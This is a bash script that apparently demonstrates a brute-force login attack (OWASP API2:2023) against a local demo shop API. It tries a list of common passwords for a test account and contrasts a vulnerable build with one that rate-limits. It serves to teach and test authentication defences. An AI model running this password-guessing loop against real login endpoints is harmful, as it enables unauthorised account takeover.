#!/usr/bin/env bash
# Demo força bruta (API2:2023): testa senhas comuns na conta do Bob.
# vulneravel: acerta "123456" na 7ª tentativa | seguro: 429 a partir da 6ª
API="http://localhost:3000"
EMAIL="bob@loja.test"

for senha in senha bob123 password qwerty 12345678 abc123 123456 admin; do
  status=$(curl -s -o /dev/null -w '%{http_code}' "$API/auth/login" \
    -H "Content-Type: application/json" -d "{\"email\":\"$EMAIL\",\"senha\":\"$senha\"}")
  echo "$senha -> $status"
  [ "$status" = "200" ] && { echo "Senha encontrada: $senha"; exit 0; }
done
echo "Senha não encontrada"
exit 1
